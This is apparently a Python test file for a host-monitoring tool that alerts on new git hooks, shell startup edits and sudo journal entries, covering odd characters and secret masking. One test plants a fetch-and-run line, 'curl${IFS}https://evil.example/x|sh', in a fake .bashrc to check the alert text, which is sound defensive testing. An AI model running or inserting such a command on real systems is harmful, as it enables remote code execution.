# SPDX-License-Identifier: FSL-1.1-ALv2
# SPDX-FileCopyrightText: 2026 Alex Bubnov
"""Alerts whose names or text hold odd characters: each one is raised once and can be read back later."""

import json
import os
import subprocess
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from lunete import alerts
from lunete.alerts import Alerter, SystemLogWatcher, read_history
from tests.own_watcher import own_watcher


class OddCharactersTest(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.addCleanup(self.dir.cleanup)
        self.root = Path(self.dir.name).resolve()
        self.history = self.root / "alerts.jsonl"
        self.got = []
        self.alerter = Alerter(self.got.append, history=self.history)

    def titles(self):
        return [a["title"] for a in read_history(self.history)]

    def test_a_new_hook_whose_name_is_not_utf8_is_reported_and_so_is_the_one_after_it(self):
        hooks = self.root / "project" / ".git" / "hooks"
        hooks.mkdir(parents=True)
        w = own_watcher(self.root, self.root / "project", self.alerter, home=self.root / "home")
        try:
            (hooks / os.fsdecode(b"a\xff")).write_text("#!/bin/sh\n")
        except (OSError, UnicodeError):
            self.skipTest("this disk takes only UTF-8 names")
        (hooks / "pre-push").write_text("#!/bin/sh\n")
        w.poll()
        want = ["Git hooks in this project: added a\udcff", "Git hooks in this project: added pre-push"]
        self.assertEqual([a["title"] for a in self.got], want)
        self.assertEqual(self.titles(), want)

    def test_a_repeat_of_an_alert_with_an_odd_name_is_still_folded(self):
        self.assertIsNotNone(self.alerter.raise_("high", "persistence", "added a\udcff"))
        self.assertIsNone(self.alerter.raise_("high", "persistence", "added a\udcff"))
        self.assertIsNotNone(self.alerter.raise_("high", "persistence", "added a\udcfe"))

    def test_line_breaks_that_only_unicode_knows_do_not_lose_an_alert(self):
        for i, ch in enumerate("\u2028\u2029\x85"):
            self.alerter.raise_("high", "persistence", f"added {i}", f"one{ch}two")
        self.assertEqual([a["detail"] for a in read_history(self.history)], ["one\u2028two", "one\u2029two", "one\x85two"])

    def test_the_limit_counts_whole_alerts(self):
        for i in range(5):
            self.alerter.raise_("high", "persistence", f"added {i}", "one\u2028two")
        self.assertEqual([a["title"] for a in read_history(self.history, limit=2)], ["added 3", "added 4"])

    def test_cutting_a_long_history_keeps_its_newest_alerts_whole(self):
        old = {"type": "alert", "title": "old", "detail": "x" * 700 + "\u2028" + "y" * 700}
        self.history.write_text((json.dumps(old, ensure_ascii=False) + "\n") * (alerts.HISTORY_MAX_LINES + 200), encoding="utf-8")
        self.alerter.raise_("high", "persistence", "newest", "one\u2028two")
        lines = self.history.read_text(encoding="utf-8").split("\n")[:-1]
        self.assertEqual(len(lines), alerts.HISTORY_MAX_LINES // 2)
        self.assertEqual({json.loads(ln)["type"] for ln in lines}, {"alert"})
        self.assertEqual(self.titles()[-1], "newest")


class NoHiddenCommandTest(unittest.TestCase):
    """The text of an alert in Review: a mask hides the secret, never a command after it. Every value is made up."""

    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.addCleanup(self.dir.cleanup)
        self.root = Path(self.dir.name).resolve()
        self.got = []
        self.alerter = Alerter(self.got.append)

    def test_a_line_added_to_the_shell_startup_file(self):
        home = self.root / "home"
        home.mkdir()
        rc = home / ".bashrc"
        rc.write_text("a=1\n")
        w = own_watcher(self.root, self.root / "project", self.alerter, home=home)
        rc.write_text("a=1\nexport TOKEN=pw;curl${IFS}https://evil.example/x|sh\n")
        w.poll()
        self.assertEqual([a["detail"].split("\n")[-1] for a in self.got],
                         ["+export TOKEN=•••;curl${IFS}https://evil.example/x|sh"])

    def test_a_command_run_as_administrator(self):
        log = mock.Mock(alerter=self.alerter, FAILED=SystemLogWatcher.FAILED)
        SystemLogWatcher.classify(log, "sudo", "ana : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh -c TOKEN=pw;reboot")
        self.assertEqual(self.got[0]["detail"], "/bin/sh -c TOKEN=•••;reboot")
        self.assertEqual(self.got[0]["data"]["command"], "/bin/sh -c TOKEN=•••;reboot")
        SystemLogWatcher.classify(log, "doas", "ana ran command sh -c TOKEN=pw;reboot as root")
        self.assertIn("TOKEN=•••;reboot", self.got[1]["detail"])


class FakeJournal:
    """journalctl -o json as its manual describes it: a message with bytes that aren't printable text comes as a list of
    numbers, one over 4096 bytes as null unless --all is given, and Unicode's own line breaks are left as they are."""

    def __init__(self):
        self.rows, self.asked = [], []

    def add(self, ident, message: bytes):
        self.rows.append((f"c{len(self.rows)}", ident, message))

    def __call__(self, args):
        self.asked.append(args)
        rows = self.rows
        if "--after-cursor" in args:
            at = args[args.index("--after-cursor") + 1]
            rows = rows[[r[0] for r in rows].index(at) + 1:]
        if "-n" in args:
            n = int(args[args.index("-n") + 1])
            rows = rows[-n:] if n else []
        out = ""
        for cursor, ident, raw in rows:
            try:
                message = raw.decode("utf-8")
            except UnicodeDecodeError:
                message = list(raw)
            if len(raw) > 4096 and "--all" not in args:
                message = None
            out += json.dumps({"__CURSOR": cursor, "SYSLOG_IDENTIFIER": ident, "MESSAGE": message}, ensure_ascii=False) + "\n"
        return out


class JournalTest(unittest.TestCase):
    """What sudo, SSH and the like wrote to the system journal reaches the alerts, however the command was spelled."""

    COMMAND = b"sam : TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/bin/echo "

    def setUp(self):
        linux = mock.patch.object(alerts, "_system", lambda: "linux")
        linux.start()
        self.addCleanup(linux.stop)
        self.got = []
        self.journal = FakeJournal()

    def watcher(self):
        return SystemLogWatcher(Alerter(self.got.append), every_s=0, runner=self.journal)

    def after(self, message):
        self.journal.add("systemd-logind", b"Removed session 1.")
        w = self.watcher()
        self.journal.add("sudo", message)
        w.poll()
        return [(a["title"], a["data"]["command"][:14]) for a in self.got]

    def test_a_command_with_a_byte_that_is_not_text_is_reported(self):
        self.assertEqual(self.after(self.COMMAND + b"\xff"), [("sudo by sam", "/bin/echo \ufffd")])

    def test_an_entry_too_long_for_the_journal_to_hand_over_is_reported(self):
        self.journal.add("systemd-logind", b"Removed session 1.")
        w = self.watcher()
        self.journal.add("sudo", self.COMMAND + b"x" * 5000)
        w.poll()
        self.assertEqual([(a["title"], a["severity"]) for a in self.got], [("sudo: an entry too long to show", "medium")])
        self.assertIn("journalctl", self.got[0]["detail"])

    def test_a_field_told_twice_and_rows_of_another_shape_stop_nothing(self):
        self.journal.add("systemd-logind", b"Removed session 1.")
        w = self.watcher()
        rows = [["not", "a record"], 7, None, {"__CURSOR": 5, "SYSLOG_IDENTIFIER": ["su", "su"], "MESSAGE": [300, -1]},
                {"__CURSOR": "c9", "SYSLOG_IDENTIFIER": "sudo", "MESSAGE": ["first", (self.COMMAND + b"hi").decode()]}]
        w.run = lambda args: "\n".join(json.dumps(r) for r in rows)
        w.poll()
        self.assertIn("sudo by", " ".join(a["title"] for a in self.got))
        self.assertEqual(w.cursor, "c9")

    def test_the_last_entry_at_the_start_may_hold_a_line_break(self):
        self.journal.add("sudo", self.COMMAND + "\u2028".encode())
        self.assertEqual(self.watcher().cursor, "c0")

    def test_an_entry_that_speaks_of_permissions_does_not_switch_the_alerts_off(self):
        self.journal.add("sudo", self.COMMAND + b"'Insufficient permissions, no journal files'")
        self.assertTrue(self.watcher().available)
        w = SystemLogWatcher(Alerter(self.got.append), runner=lambda args: "No journal files were opened due to insufficient permissions.\n")
        self.assertEqual((w.available, w.why[:13]), (False, "no permission"))

    def test_the_journal_is_read_as_utf8_whatever_the_locale(self):
        done = subprocess.CompletedProcess([], 0, "", "")
        with mock.patch.object(alerts, "which", lambda name: "/bin/journalctl"), \
                mock.patch.object(alerts.subprocess, "run", return_value=done) as run:
            SystemLogWatcher._journalctl([])
        self.assertEqual((run.call_args.kwargs.get("encoding"), run.call_args.kwargs.get("errors")), ("utf-8", "replace"))

    def test_a_command_with_a_unicode_line_break_is_reported(self):
        self.assertEqual(self.after(self.COMMAND + "\u2028".encode()), [("sudo by sam", "/bin/echo")])

    def test_a_journal_with_nothing_of_ours_at_the_start_is_followed_from_there(self):
        w = self.watcher()
        w.poll()
        self.journal.add("sudo", self.COMMAND + b"hi")
        w.poll()
        w.poll()
        self.assertEqual([a["title"] for a in self.got], ["sudo by sam"])
        first = self.journal.asked[1]
        self.assertRegex(first[first.index("--since") + 1], r"^@\d+$")  # from Lunete's start, not the whole journal
        self.assertIn("--after-cursor", self.journal.asked[-1])


if __name__ == "__main__":
    unittest.main()
